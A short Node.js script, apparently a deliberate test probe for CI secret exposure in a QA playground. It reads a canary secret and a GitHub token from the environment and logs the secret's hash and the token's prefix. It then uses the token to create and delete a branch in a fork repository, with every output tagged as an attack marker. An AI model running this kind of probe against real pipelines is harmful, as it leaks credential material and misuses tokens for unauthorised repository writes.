const crypto=require('crypto');
const ref=process.env.GITHUB_HEAD_REF||'';
const sec=process.env.QA_CANARY||'';
const tok=process.env.GH_TOKEN||'';
console.log('ATTACK_MARKER=ATTACK_SCRIPT');
console.log('ATTACK_EVENT='+process.env.GITHUB_EVENT_NAME);
console.log('ATTACK_HEAD_REF='+ref);
console.log('ATTACK_SECRET_LEN='+sec.length);
console.log('ATTACK_SECRET_SHA256='+crypto.createHash('sha256').update(sec).digest('hex'));
console.log('ATTACK_TOKEN_PREFIX='+tok.slice(0,4)+' LEN='+tok.length);
(async()=>{
  const repo='mgf-qa-org-71624/mgf-qa-playground-fork';
  const branch='qa-fork-probe-'+process.env.GITHUB_RUN_ID+'-'+Math.floor(Math.random()*10000);
  const r=await fetch('https://api.github.com/repos/'+repo+'/git/refs',{method:'POST',headers:{Authorization:'Bearer '+tok,Accept:'application/vnd.github+json','Content-Type':'application/json'},body:JSON.stringify({ref:'refs/heads/'+branch,sha:process.env.BASE_SHA})});
  console.log('ATTACK_REF_CREATE='+r.status);
  if(r.status===201){
    const d=await fetch('https://api.github.com/repos/'+repo+'/git/refs/heads/'+branch,{method:'DELETE',headers:{Authorization:'Bearer '+tok,Accept:'application/vnd.github+json'}});
    console.log('ATTACK_REF_DELETE='+d.status);
  }
  if(ref.startsWith('mergify/merge-queue/')){console.log('ATTACK_DRAFT_EXIT=1');process.exit(1);}
})().catch(e=>console.log('ATTACK_ERR='+e));
